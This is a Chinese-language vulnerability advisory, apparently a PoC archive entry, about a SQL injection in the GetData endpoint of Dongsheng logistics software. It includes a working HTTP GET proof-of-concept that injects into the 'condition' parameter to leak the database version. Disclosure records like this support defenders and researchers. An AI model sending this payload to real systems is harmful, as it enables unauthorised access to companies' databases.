---
title: 东胜物流软件 /MvcShipping/MsAnnounce/GetData SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入
vendor: 东胜
product: 东胜物流软件
published: '2026-02-28'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/7oRLfPQvVxRzm3OMHvs7AfrUCE2eczGzOhmA95vPDFbrksfGTOkkrU17dRni1yD87BVHCkS-NS2ThaVj3_BTxFaLgMQbd9D35BV0o6fEPBioKI64REnSP9QuyFC6hA
references:
- https://mrxn.net/jswz/dongsheng-MsAnnounce-GetData-sqli.html
- https://zone.ci/secarticles/wx/502690.html
- https://www.gm7.org/archives/45234
---

# 东胜物流软件 /MvcShipping/MsAnnounce/GetData SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7oRLfPQvVxRzm3OMHvs7AfrUCE2eczGzOhmA95vPDFbrksfGTOkkrU17dRni1yD87BVHCkS-NS2ThaVj3_BTxFaLgMQbd9D35BV0o6fEPBioKI64REnSP9QuyFC6hA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入
- **影响产品**：东胜物流软件
- **收录日期**：2026-02-28
- **PoC 状态**：Public

## 描述

东胜物流软件的 /MvcShipping/MsAnnounce/GetData 接口存在 SQL 注入漏洞。该接口在处理 condition 参数时未进行充分的输入校验和参数化绑定，攻击者可通过构造恶意的 SQL 查询（如注入条件 +1 &lt;@@VERSION），从而泄露数据库的版本信息，并进一步进行数据库信息的提取。

## PoC

```http
GET /MvcShipping/MsAnnounce/GetData?handle=edit&condition=+1+%3C@@VERSION-- HTTP/1.1
```

独立文件：[`pocs/2026/2026_东胜物流软件-mvcshipping-msannounce-getdata-sql-注入漏洞.http`](../../pocs/2026/2026_东胜物流软件-mvcshipping-msannounce-getdata-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://mrxn.net/jswz/dongsheng-MsAnnounce-GetData-sqli.html
- https://zone.ci/secarticles/wx/502690.html
- https://www.gm7.org/archives/45234
